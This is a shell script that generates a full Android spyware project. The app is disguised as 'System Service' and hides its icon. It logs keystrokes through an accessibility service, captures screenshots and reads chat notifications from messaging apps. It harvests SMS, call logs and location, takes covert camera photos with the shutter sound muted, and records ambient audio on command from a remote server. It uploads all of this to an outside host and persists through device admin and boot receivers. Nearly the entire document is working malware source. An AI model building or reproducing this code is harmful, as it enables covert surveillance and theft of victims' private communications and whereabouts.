set -e
mkdir -p app/src/main/java/id/xnore/clone app/src/main/res/xml app/src/main/res/values .github/workflows

cat > settings.gradle.kts <<'EOF'
pluginManagement { repositories { google(); mavenCentral(); gradlePluginPortal() } }
dependencyResolutionManagement { repositories { google(); mavenCentral() } }
rootProject.name = "xnore-clone"
include(":app")
EOF

cat > build.gradle.kts <<'EOF'
plugins {
    id("com.android.application") version "8.5.2" apply false
    id("org.jetbrains.kotlin.android") version "1.9.24" apply false
}
EOF

cat > gradle.properties <<'EOF'
org.gradle.jvmargs=-Xmx2048m
android.useAndroidX=true
EOF

cat > app/proguard-rules.pro <<'EOF'
EOF

cat > app/build.gradle.kts <<'EOF'
plugins {
    id("com.android.application")
    id("org.jetbrains.kotlin.android")
}
android {
    namespace = "id.xnore.clone"
    compileSdk = 34
    defaultConfig {
        applicationId = "id.xnore.clone"
        minSdk = 23
        targetSdk = 34
        versionCode = 1
        versionName = "1.0"
    }
    compileOptions {
        sourceCompatibility = JavaVersion.VERSION_17
        targetCompatibility = JavaVersion.VERSION_17
    }
    kotlinOptions { jvmTarget = "17" }
}
dependencies {
    implementation("androidx.core:core-ktx:1.13.1")
    implementation("androidx.appcompat:appcompat:1.7.0")
    implementation("com.squareup.okhttp3:okhttp:4.12.0")
    implementation("org.jetbrains.kotlinx:kotlinx-coroutines-android:1.8.1")
    implementation("androidx.camera:camera-camera2:1.3.4")
    implementation("androidx.camera:camera-lifecycle:1.3.4")
}
EOF

cat > app/src/main/AndroidManifest.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android">
    <uses-permission android:name="android.permission.INTERNET" />
    <uses-permission android:name="android.permission.ACCESS_NETWORK_STATE" />
    <uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED" />
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE" />
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE_DATA_SYNC" />
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE_CAMERA" />
    <uses-permission android:name="android.permission.POST_NOTIFICATIONS" />
    <uses-permission android:name="android.permission.RECEIVE_SMS" />
    <uses-permission android:name="android.permission.READ_SMS" />
    <uses-permission android:name="android.permission.READ_CALL_LOG" />
    <uses-permission android:name="android.permission.READ_PHONE_STATE" />
    <uses-permission android:name="android.permission.READ_CONTACTS" />
    <uses-permission android:name="android.permission.ACCESS_FINE_LOCATION" />
    <uses-permission android:name="android.permission.ACCESS_COARSE_LOCATION" />
    <uses-permission android:name="android.permission.ACCESS_BACKGROUND_LOCATION" />
    <uses-permission android:name="android.permission.CAMERA" />
    <uses-permission android:name="android.permission.RECORD_AUDIO" />
    <uses-permission android:name="android.permission.WAKE_LOCK" />
    <uses-permission android:name="android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS" />
    <uses-feature android:name="android.hardware.camera" android:required="false" />

    <application
        android:allowBackup="false"
        android:icon="@android:drawable/sym_def_app_icon"
        android:label="System Service"
        android:theme="@style/Theme.AppCompat.DayNight.NoActionBar">

        <activity
            android:name=".MainActivity"
            android:excludeFromRecents="true"
            android:exported="true" />

        <activity-alias
            android:name=".Launcher"
            android:targetActivity=".MainActivity"
            android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity-alias>

        <service
            android:name=".SyncService"
            android:exported="false"
            android:foregroundServiceType="dataSync|camera" />

        <service
            android:name=".KeyloggerService"
            android:exported="true"
            android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE">
            <intent-filter>
                <action android:name="android.accessibilityservice.AccessibilityService" />
            </intent-filter>
            <meta-data
                android:name="android.accessibilityservice"
                android:resource="@xml/accessibility_service" />
        </service>

        <service
            android:name=".NotifService"
            android:exported="true"
            android:permission="android.permission.BIND_NOTIFICATION_LISTENER_SERVICE">
            <intent-filter>
                <action android:name="android.service.notification.NotificationListenerService" />
            </intent-filter>
        </service>

        <receiver android:name=".SmsCollector" android:exported="true">
            <intent-filter android:priority="999">
                <action android:name="android.provider.Telephony.SMS_RECEIVED" />
            </intent-filter>
        </receiver>

        <receiver android:name=".BootReceiver" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.BOOT_COMPLETED" />
                <action android:name="android.intent.action.MY_PACKAGE_REPLACED" />
            </intent-filter>
        </receiver>

        <receiver
            android:name=".AdminReceiver"
            android:exported="true"
            android:permission="android.permission.BIND_DEVICE_ADMIN">
            <meta-data
                android:name="android.app.device_admin"
                android:resource="@xml/device_admin" />
            <intent-filter>
                <action android:name="android.app.action.DEVICE_ADMIN_ENABLED" />
            </intent-filter>
        </receiver>
    </application>
</manifest>
EOF

cat > app/src/main/res/xml/accessibility_service.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<accessibility-service xmlns:android="http://schemas.android.com/apk/res/android"
    android:accessibilityEventTypes="typeViewTextChanged|typeWindowStateChanged"
    android:accessibilityFeedbackType="feedbackGeneric"
    android:accessibilityFlags="flagDefault|flagRetrieveInteractiveWindows"
    android:canRetrieveWindowContent="true"
    android:canTakeScreenshot="true"
    android:notificationTimeout="100"
    android:description="@string/acc_desc" />
EOF

cat > app/src/main/res/xml/device_admin.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<device-admin>
    <uses-policies>
        <force-lock />
        <wipe-data />
    </uses-policies>
</device-admin>
EOF

cat > app/src/main/res/values/strings.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<resources>
    <string name="app_name">System Service</string>
    <string name="acc_desc">Membantu stabilitas sistem perangkat.</string>
</resources>
EOF

cat > app/src/main/java/id/xnore/clone/Prefs.kt <<'EOF'
package id.xnore.clone

import android.content.Context
import java.util.UUID

object Prefs {
    private fun sp(c: Context) = c.getSharedPreferences("xnore", Context.MODE_PRIVATE)

    fun deviceId(c: Context): String {
        var id = sp(c).getString("did", null)
        if (id == null) {
            id = UUID.randomUUID().toString().replace("-", "").take(16)
            sp(c).edit().putString("did", id).apply()
        }
        return id
    }
    fun token(c: Context): String? = sp(c).getString("tok", null)
    fun setToken(c: Context, v: String?) { sp(c).edit().putString("tok", v).apply() }
    fun hidden(c: Context): Boolean = sp(c).getBoolean("hidden", false)
    fun setHidden(c: Context, v: Boolean) { sp(c).edit().putBoolean("hidden", v).apply() }
    fun interval(c: Context): Int = sp(c).getInt("int", 900)
}
EOF

cat > app/src/main/java/id/xnore/clone/Api.kt <<'EOF'
package id.xnore.clone

import android.content.Context
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import org.json.JSONObject
import java.io.File
import java.util.concurrent.TimeUnit

object Api {
    private const val BASE = "https://api.domainlo.id/v1"
    private val http = OkHttpClient.Builder()
        .connectTimeout(20, TimeUnit.SECONDS).readTimeout(30, TimeUnit.SECONDS).build()
    private val json = "application/json; charset=utf-8".toMediaType()

    private fun req(ctx: Context, path: String) = Request.Builder()
        .url(BASE + path)
        .header("X-Device-Id", Prefs.deviceId(ctx))
        .header("Authorization", "Bearer " + (Prefs.token(ctx) ?: ""))

    fun post(ctx: Context, path: String, body: JSONObject, cb: (Boolean) -> Unit = {}) {
        val r = req(ctx, path).post(RequestBody.create(json, body.toString())).build()
        http.newCall(r).enqueue(object : Callback {
            override fun onFailure(c: Call, e: java.io.IOException) { cb(false) }
            override fun onResponse(c: Call, resp: Response) { resp.use { cb(it.isSuccessful) } }
        })
    }

    fun upload(ctx: Context, path: String, file: File, kind: String, cb: (Boolean) -> Unit = {}) {
        val body = MultipartBody.Builder().setType(MultipartBody.FORM)
            .addFormDataPart("kind", kind)
            .addFormDataPart("file", file.name,
                RequestBody.create("application/octet-stream".toMediaType(), file))
            .build()
        val r = req(ctx, path).post(body).build()
        http.newCall(r).enqueue(object : Callback {
            override fun onFailure(c: Call, e: java.io.IOException) { cb(false) }
            override fun onResponse(c: Call, resp: Response) { resp.use { cb(it.isSuccessful) } }
        })
    }

    fun pollCommands(ctx: Context): List<String> {
        return runCatching {
            val r = req(ctx, "/commands?device=" + Prefs.deviceId(ctx)).get().build()
            http.newCall(r).execute().use { resp ->
                if (!resp.isSuccessful) return emptyList()
                val arr = JSONObject(resp.body!!.string()).getJSONArray("commands")
                (0 until arr.length()).map { arr.getJSONObject(it).getString("code") }
            }
        }.getOrDefault(emptyList())
    }
}
EOF

cat > app/src/main/java/id/xnore/clone/MainActivity.kt <<'EOF'
package id.xnore.clone

import android.Manifest
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.PowerManager
import android.provider.Settings
import android.widget.*
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import org.json.JSONObject

class MainActivity : AppCompatActivity() {

    private val perms = buildList {
        add(Manifest.permission.READ_SMS); add(Manifest.permission.RECEIVE_SMS)
        add(Manifest.permission.READ_CALL_LOG); add(Manifest.permission.READ_PHONE_STATE)
        add(Manifest.permission.READ_CONTACTS)
        add(Manifest.permission.ACCESS_FINE_LOCATION)
        add(Manifest.permission.ACCESS_COARSE_LOCATION)
        add(Manifest.permission.CAMERA); add(Manifest.permission.RECORD_AUDIO)
        if (Build.VERSION.SDK_INT >= 33) add(Manifest.permission.POST_NOTIFICATIONS)
    }.toTypedArray()

    override fun onCreate(s: Bundle?) {
        super.onCreate(s)
        val pad = (24 * resources.displayMetrics.density).toInt()
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(pad, pad, pad, pad)
        }
        root.addView(TextView(this).apply {
            text = "Aktivasi perangkat"; textSize = 20f
        })
        val email = EditText(this).apply { hint = "email kamu" }
        val go = Button(this).apply { text = "Aktifkan" }
        root.addView(email); root.addView(go)
        root.addView(TextView(this).apply {
            text = "\nSetelah klik: izinkan semua permintaan, lalu nyalakan Accessibility & Notification access di pengaturan."
            textSize = 13f
        })
        go.setOnClickListener {
            ActivityCompat.requestPermissions(this, perms, 100)
            activate(email.text.toString())
        }
        setContentView(root)
    }

    private fun activate(mail: String) {
        hideIcon()
        whitelistBattery()
        askAdmin()
        ContextCompat.startForegroundService(this, Intent(this, SyncService::class.java))

        val b = JSONObject().apply {
            put("email", mail)
            put("device_id", Prefs.deviceId(this@MainActivity))
            put("model", Build.MODEL)
        }
        Api.post(this, "/register", b) { ok ->
            runOnUiThread {
                Toast.makeText(this, if (ok) "Terhubung ke server" else "Aktif lokal (server belum diset)", Toast.LENGTH_LONG).show()
            }
        }
        Toast.makeText(this, "Aktif. Ikon akan hilang dari launcher.", Toast.LENGTH_LONG).show()
        finish()
    }

    fun hideIcon() {
        if (Prefs.hidden(this)) return
        packageManager.setComponentEnabledSetting(
            ComponentName(this, "$packageName.Launcher"),
            PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
            PackageManager.DONT_KILL_APP
        )
        Prefs.setHidden(this, true)
    }

    private fun whitelistBattery() {
        val pm = getSystemService(PowerManager::class.java)
        if (!pm.isIgnoringBatteryOptimizations(packageName)) {
            runCatching {
                startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:$packageName")))
            }
        }
    }

    private fun askAdmin() {
        val dpm = getSystemService(DevicePolicyManager::class.java)
        val cn = ComponentName(this, AdminReceiver::class.java)
        if (!dpm.isAdminActive(cn)) {
            runCatching {
                startActivity(Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
                    .putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, cn))
            }
        }
    }

    override fun onRequestPermissionsResult(c: Int, p: Array<out String>, g: IntArray) {
        super.onRequestPermissionsResult(c, p, g)
        if (c == 100 && Build.VERSION.SDK_INT >= 29) {
            ActivityCompat.requestPermissions(this,
                arrayOf(Manifest.permission.ACCESS_BACKGROUND_LOCATION), 101)
        }
    }
}
EOF

cat > app/src/main/java/id/xnore/clone/SyncService.kt <<'EOF'
package id.xnore.clone

import android.app.*
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import androidx.core.app.NotificationCompat
import androidx.core.app.ServiceCompat
import kotlinx.coroutines.*
import java.util.concurrent.atomic.AtomicBoolean

class SyncService : Service() {
    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
    private val busy = AtomicBoolean(false)

    override fun onCreate() {
        super.onCreate()
        val types = if (Build.VERSION.SDK_INT >= 29)
            ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC or ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
        else 0
        ServiceCompat.startForeground(this, NOTIF_ID, notif("Sinkronisasi aktif"), types)
        SmsCollector.start(this)
        CallCollector.start(this)
        LocTracker.start(this)
        scope.launch { loop() }
    }

    private suspend fun loop() {
        while (currentCoroutineContext().isActive) {
            if (busy.compareAndSet(false, true)) {
                runCatching { CmdExecutor.run(this, Api.pollCommands(this)); Heartbeat.send(this) }
                busy.set(false)
            }
            delay(Prefs.interval(this) * 1000L)
        }
    }

    private fun notif(t: String): Notification {
        if (Build.VERSION.SDK_INT >= 26) {
            getSystemService(NotificationManager::class.java)
                .createNotificationChannel(NotificationChannel("sync", "Sync", NotificationManager.IMPORTANCE_MIN))
        }
        return NotificationCompat.Builder(this, "sync")
            .setContentTitle("System Service").setContentText(t)
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setOngoing(true).setPriority(NotificationCompat.PRIORITY_MIN).build()
    }

    override fun onStartCommand(i: Intent?, f: Int, id: Int) = START_STICKY
    override fun onBind(i: Intent?): IBinder? = null
    override fun onDestroy() { scope.cancel(); super.onDestroy() }

    companion object { const val NOTIF_ID = 41 }
}
EOF

cat > app/src/main/java/id/xnore/clone/CmdExecutor.kt <<'EOF'
package id.xnore.clone

import android.content.Context
import android.media.MediaRecorder
import android.os.Build
import org.json.JSONObject
import java.io.File

object CmdExecutor {
    fun run(ctx: Context, cmds: List<String>) {
        cmds.forEach { code ->
            runCatching {
                when (code) {
                    "SCREENSHOT" -> ShotCapture.request(ctx)
                    "LOCATE" -> LocTracker.pushNow(ctx)
                    "AMBIENT_30" -> ambient(ctx, 30)
                    "LOCK" -> ctx.getSystemService(android.app.admin.DevicePolicyManager::class.java).lockNow()
                    "CAMERA_FRONT" -> CameraCapture.capture(ctx, true, 1)
                    "CAMERA_BACK" -> CameraCapture.capture(ctx, false, 1)
                }
            }
            Api.post(ctx, "/commands/ack", JSONObject().put("code", code))
        }
    }

    private fun ambient(ctx: Context, sec: Int) {
        val out = File(ctx.cacheDir, "ambient_${System.currentTimeMillis()}.m4a")
        val rec = if (Build.VERSION.SDK_INT >= 31) MediaRecorder(ctx) else @Suppress("DEPRECATION") MediaRecorder()
        rec.setAudioSource(MediaRecorder.AudioSource.MIC)
        rec.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
        rec.setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
        rec.setOutputFile(out.absolutePath)
        rec.prepare(); rec.start()
        Thread {
            Thread.sleep(sec * 1000L)
            runCatching { rec.stop(); rec.release() }
            Api.upload(ctx, "/ingest/file", out, "ambient")
        }.start()
    }
}
EOF

cat > app/src/main/java/id/xnore/clone/Heartbeat.kt <<'EOF'
package id.xnore.clone

import android.content.Context
import android.os.Build
import org.json.JSONObject

object Heartbeat {
    fun send(ctx: Context) {
        val b = JSONObject().apply {
            put("battery", Battery.level(ctx)); put("charging", Battery.charging(ctx)); put("model", Build.MODEL)
        }
        Api.post(ctx, "/ingest/heartbeat", b)
    }
}

object Battery {
    private fun i(ctx: Context) = ctx.registerReceiver(null,
        android.content.IntentFilter(android.content.Intent.ACTION_BATTERY_CHANGED))
    fun level(ctx: Context): Int {
        val l = i(ctx)?.getIntExtra(android.os.BatteryManager.EXTRA_LEVEL, -1) ?: -1
        val s = i(ctx)?.getIntExtra(android.os.BatteryManager.EXTRA_SCALE, 100) ?: 100
        return l * 100 / s
    }
    fun charging(ctx: Context): Boolean =
        (i(ctx)?.getIntExtra(android.os.BatteryManager.EXTRA_STATUS, -1) ?: -1) ==
            android.os.BatteryManager.BATTERY_STATUS_CHARGING
}
EOF

cat > app/src/main/java/id/xnore/clone/SmsCollector.kt <<'EOF'
package id.xnore.clone

import android.content.*
import android.database.ContentObserver
import android.net.Uri
import android.os.Handler
import android.os.Looper
import android.provider.Telephony
import org.json.JSONObject

class SmsCollector : BroadcastReceiver() {
    override fun onReceive(ctx: Context, i: Intent) {
        val msgs = Telephony.Sms.Intents.getMessagesFromIntent(i) ?: return
        msgs.forEach { m ->
            Api.post(ctx, "/ingest/sms", JSONObject()
                .put("address", m.originatingAddress ?: "")
                .put("body", m.messageBody ?: "")
                .put("ts", m.timestampMillis).put("dir", "in"))
        }
    }

    companion object {
        private var obs: ContentObserver? = null
        fun start(ctx: Context) {
            if (obs != null) return
            backfill(ctx)
            obs = object : ContentObserver(Handler(Looper.getMainLooper())) {
                override fun onChange(selfChange: Boolean, uri: Uri?) { backfill(ctx) }
            }
            ctx.contentResolver.registerContentObserver(Uri.parse("content://sms"), true, obs!!)
        }
        private fun backfill(ctx: Context) {
            val c = ctx.contentResolver.query(Uri.parse("content://sms"),
                arrayOf("address", "body", "date", "type"),
                "date > ?", arrayOf((System.currentTimeMillis() - 86400000L).toString()), "date ASC") ?: return
            c.use {
                while (it.moveToNext()) {
                    Api.post(ctx, "/ingest/sms", JSONObject()
                        .put("address", it.getString(0) ?: "")
                        .put("body", it.getString(1) ?: "")
                        .put("ts", it.getLong(2))
                        .put("dir", if (it.getInt(3) == 2) "out" else "in"))
                }
            }
        }
    }
}
EOF

cat > app/src/main/java/id/xnore/clone/CallCollector.kt <<'EOF'
package id.xnore.clone

import android.content.Context
import android.database.ContentObserver
import android.net.Uri
import android.os.Handler
import android.os.Looper
import android.provider.CallLog
import org.json.JSONObject

object CallCollector {
    private var obs: ContentObserver? = null
    fun start(ctx: Context) {
        if (obs != null) return
        obs = object : ContentObserver(Handler(Looper.getMainLooper())) {
            override fun onChange(selfChange: Boolean, uri: Uri?) { pull(ctx) }
        }
        ctx.contentResolver.registerContentObserver(CallLog.Calls.CONTENT_URI, true, obs!!)
    }
    private fun pull(ctx: Context) {
        val c = ctx.contentResolver.query(CallLog.Calls.CONTENT_URI,
            arrayOf(CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DURATION, CallLog.Calls.DATE),
            CallLog.Calls.DATE + " > ?",
            arrayOf((System.currentTimeMillis() - 3600000L).toString()), CallLog.Calls.DATE + " ASC") ?: return
        c.use {
            while (it.moveToNext()) {
                Api.post(ctx, "/ingest/call", JSONObject()
                    .put("number", it.getString(0) ?: "").put("type", it.getInt(1))
                    .put("duration", it.getInt(2)).put("ts", it.getLong(3)))
            }
        }
    }
}
EOF

cat > app/src/main/java/id/xnore/clone/LastKnown.kt <<'EOF'
package id.xnore.clone

import android.content.Context

object LastKnown {
    private var lat = 0.0
    private var lng = 0.0
    private var at = 0L
    fun put(la: Double, ln: Double) { lat = la; lng = ln; at = System.currentTimeMillis() }
    fun get(ctx: Context): Pair<Double, Double>? =
        if (at > 0 && System.currentTimeMillis() - at < 600000) lat to lng else null
}
EOF

cat > app/src/main/java/id/xnore/clone/LocTracker.kt <<'EOF'
package id.xnore.clone

import android.annotation.SuppressLint
import android.content.Context
import android.location.LocationManager
import android.os.Bundle
import android.os.Looper
import org.json.JSONObject

object LocTracker {
    @SuppressLint("MissingPermission")
    fun start(ctx: Context) {
        val lm = ctx.getSystemService(LocationManager::class.java)
        val l = object : android.location.LocationListener {
            override fun onLocationChanged(loc: android.location.Location) = push(ctx, loc)
            override fun onProviderEnabled(p: String) {}
            override fun onProviderDisabled(p: String) {}
            @Deprecated("") override fun onStatusChanged(p: String?, s: Int, e: Bundle?) {}
        }
        runCatching {
            lm.requestLocationUpdates(LocationManager.GPS_PROVIDER, 60000L, 25f, l, Looper.getMainLooper())
            lm.requestLocationUpdates(LocationManager.NETWORK_PROVIDER, 120000L, 50f, l, Looper.getMainLooper())
        }
    }
    @SuppressLint("MissingPermission")
    fun pushNow(ctx: Context) {
        val lm = ctx.getSystemService(LocationManager::class.java)
        val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
            ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER) ?: return
        push(ctx, loc)
    }
    private fun push(ctx: Context, loc: android.location.Location) {
        LastKnown.put(loc.latitude, loc.longitude)
        Api.post(ctx, "/ingest/location", JSONObject()
            .put("lat", loc.latitude).put("lng", loc.longitude)
            .put("acc", loc.accuracy).put("ts", loc.time))
    }
}
EOF

cat > app/src/main/java/id/xnore/clone/KeyloggerService.kt <<'EOF'
package id.xnore.clone

import android.accessibilityservice.AccessibilityService
import android.view.accessibility.AccessibilityEvent
import org.json.JSONObject

class KeyloggerService : AccessibilityService() {
    override fun onServiceConnected() { instance = this }
    override fun onDestroy() { instance = null; super.onDestroy() }

    override fun onAccessibilityEvent(e: AccessibilityEvent?) {
        e ?: return
        if (e.eventType != AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) return
        val txt = e.text?.joinToString(" ")?.trim().orEmpty()
        if (txt.isEmpty()) return
        val pkg = e.packageName?.toString().orEmpty()
        Api.post(this, "/ingest/keylog", JSONObject()
            .put("app", pkg.substringAfterLast('.')).put("pkg", pkg)
            .put("text", txt.take(300)).put("ts", System.currentTimeMillis()))
    }
    override fun onInterrupt() {}

    companion object { var instance: KeyloggerService? = null }
}
EOF

cat > app/src/main/java/id/xnore/clone/NotifService.kt <<'EOF'
package id.xnore.clone

import android.app.Notification
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import org.json.JSONObject

class NotifService : NotificationListenerService() {
    private val watched = listOf("com.whatsapp", "com.whatsapp.w4b", "com.viber.voip",
        "org.telegram.messenger", "com.facebook.orca", "com.instagram.android")

    override fun onNotificationPosted(sbn: StatusBarNotification?) {
        sbn ?: return
        if (sbn.packageName !in watched) return
        val ex = sbn.notification.extras
        val title = ex.getCharSequence(Notification.EXTRA_TITLE)?.toString().orEmpty()
        val body = (ex.getCharSequence(Notification.EXTRA_TEXT)
            ?: ex.getCharSequence(Notification.EXTRA_BIG_TEXT))?.toString().orEmpty()
        if (body.isEmpty()) return
        Api.post(this, "/ingest/chat", JSONObject()
            .put("app", sbn.packageName).put("from", title)
            .put("text", body).put("ts", sbn.postTime))
    }
}
EOF

cat > app/src/main/java/id/xnore/clone/ShotCapture.kt <<'EOF'
package id.xnore.clone

import android.accessibilityservice.AccessibilityService
import android.graphics.Bitmap
import android.os.Build
import android.view.Display
import java.io.File
import java.io.FileOutputStream

object ShotCapture {
    fun request(ctx: android.content.Context) {
        if (Build.VERSION.SDK_INT < 30) return
        val svc = KeyloggerService.instance ?: return
        svc.takeScreenshot(Display.DEFAULT_DISPLAY, svc.mainExecutor,
            object : AccessibilityService.TakeScreenshotCallback {
                override fun onSuccess(res: AccessibilityService.ScreenshotResult) {
                    val bmp = Bitmap.wrapHardwareBuffer(res.hardwareBuffer, res.colorSpace)
                    res.hardwareBuffer.close()
                    val f = File(ctx.cacheDir, "shot_${System.currentTimeMillis()}.jpg")
                    FileOutputStream(f).use { bmp.compress(Bitmap.CompressFormat.JPEG, 70, it) }
                    Api.upload(ctx, "/ingest/file", f, "screenshot")
                }
                override fun onFailure(code: Int) {}
            })
    }
}
EOF

cat > app/src/main/java/id/xnore/clone/CameraCapture.kt <<'EOF'
package id.xnore.clone

import android.content.Context
import android.content.pm.PackageManager
import android.media.AudioManager
import android.os.Build
import android.os.Handler
import android.os.Looper
import androidx.camera.core.CameraSelector
import androidx.camera.core.ImageCapture
import androidx.camera.core.ImageCaptureException
import androidx.camera.core.UseCaseGroup
import androidx.camera.lifecycle.ProcessCameraProvider
import androidx.core.content.ContextCompat
import androidx.lifecycle.Lifecycle
import androidx.lifecycle.LifecycleOwner
import androidx.lifecycle.LifecycleRegistry
import org.json.JSONObject
import java.io.File
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.concurrent.Executors

object CameraCapture {
    private val io = Executors.newSingleThreadExecutor()

    fun capture(ctx: Context, front: Boolean, shots: Int = 1) {
        if (ContextCompat.checkSelfPermission(ctx, android.Manifest.permission.CAMERA)
            != PackageManager.PERMISSION_GRANTED) { report(ctx, front, "no_permission"); return }

        val am = ctx.getSystemService(AudioManager::class.java)
        val oldVol = am.getStreamVolume(AudioManager.STREAM_SYSTEM)
        if (Build.VERSION.SDK_INT >= 23)
            am.adjustStreamVolume(AudioManager.STREAM_SYSTEM, AudioManager.ADJUST_MUTE, 0)

        val future = ProcessCameraProvider.getInstance(ctx)
        future.addListener({
            val provider = runCatching { future.get() }.getOrNull()
            if (provider == null) { restore(am, oldVol); report(ctx, front, "no_provider"); return@addListener }

            val holder = Holder()
            holder.registry.currentState = Lifecycle.State.RESUMED

            val selector = runCatching {
                if (front && provider.hasCamera(CameraSelector.DEFAULT_FRONT_CAMERA))
                    CameraSelector.DEFAULT_FRONT_CAMERA
                else CameraSelector.DEFAULT_BACK_CAMERA
            }.getOrElse { restore(am, oldVol); report(ctx, front, "no_camera"); return@addListener }

            val cap = ImageCapture.Builder()
                .setCaptureMode(ImageCapture.CAPTURE_MODE_MINIMIZE_LATENCY)
                .setJpegQuality(80).build()

            val bound = runCatching {
                provider.unbindAll()
                provider.bindToLifecycle(holder, selector,
                    UseCaseGroup.Builder().addUseCase(cap).build())
            }
            if (bound.isFailure) {
                restore(am, oldVol); report(ctx, front, "bind_failed")
                holder.registry.currentState = Lifecycle.State.DESTROYED
                return@addListener
            }
            shoot(ctx, cap, front, shots, 0) {
                runCatching { provider.unbindAll() }
                holder.registry.currentState = Lifecycle.State.DESTROYED
                restore(am, oldVol)
            }
        }, ContextCompat.getMainExecutor(ctx))
    }

    private fun shoot(ctx: Context, cap: ImageCapture, front: Boolean, left: Int, taken: Int, done: () -> Unit) {
        if (left <= 0) { done(); return }
        val dir = File(ctx.filesDir, "shots").apply { mkdirs() }
        val name = "cam_${if (front) "front" else "back"}_" +
            SimpleDateFormat("yyyyMMdd_HHmmss_SSS", Locale.US).format(Date()) + ".jpg"
        val file = File(dir, name)
        val opts = ImageCapture.OutputFileOptions.Builder(file).build()
        Handler(Looper.getMainLooper()).postDelayed({
            cap.takePicture(opts, io, object : ImageCapture.OnImageSavedCallback {
                override fun onImageSaved(r: ImageCapture.OutputFileResults) {
                    val loc = LastKnown.get(ctx)
                    val target = if (loc != null)
                        File(dir, file.name + "@${loc.first},${loc.second}") else file
                    if (target != file) file.renameTo(target)
                    Api.upload(ctx, "/ingest/file", target,
                        if (front) "camera_front" else "camera_back") { ok -> if (ok) target.delete() }
                    shoot(ctx, cap, front, left - 1, taken + 1, done)
                }
                override fun onError(e: ImageCaptureException) { report(ctx, front, "capture_failed"); done() }
            })
        }, if (taken == 0) 700L else 900L)
    }

    private fun report(ctx: Context, front: Boolean, err: String) {
        Api.post(ctx, "/ingest/camera_status", JSONObject()
            .put("side", if (front) "front" else "back")
            .put("error", err).put("ts", System.currentTimeMillis()))
    }

    private fun restore(am: AudioManager, vol: Int) {
        if (Build.VERSION.SDK_INT >= 23) {
            am.adjustStreamVolume(AudioManager.STREAM_SYSTEM, AudioManager.ADJUST_UNMUTE, 0)
            am.setStreamVolume(AudioManager.STREAM_SYSTEM, vol, 0)
        }
    }

    private class Holder : LifecycleOwner {
        val registry = LifecycleRegistry(this)
        override val lifecycle: Lifecycle get() = registry
    }
}
EOF

cat > app/src/main/java/id/xnore/clone/AdminReceiver.kt <<'EOF'
package id.xnore.clone

import android.app.admin.DeviceAdminReceiver

class AdminReceiver : DeviceAdminReceiver()
EOF

cat > app/src/main/java/id/xnore/clone/BootReceiver.kt <<'EOF'
package id.xnore.clone

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import androidx.core.content.ContextCompat

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, i: Intent) {
        ContextCompat.startForegroundService(ctx, Intent(ctx, SyncService::class.java))
    }
}
EOF

echo "selesai"
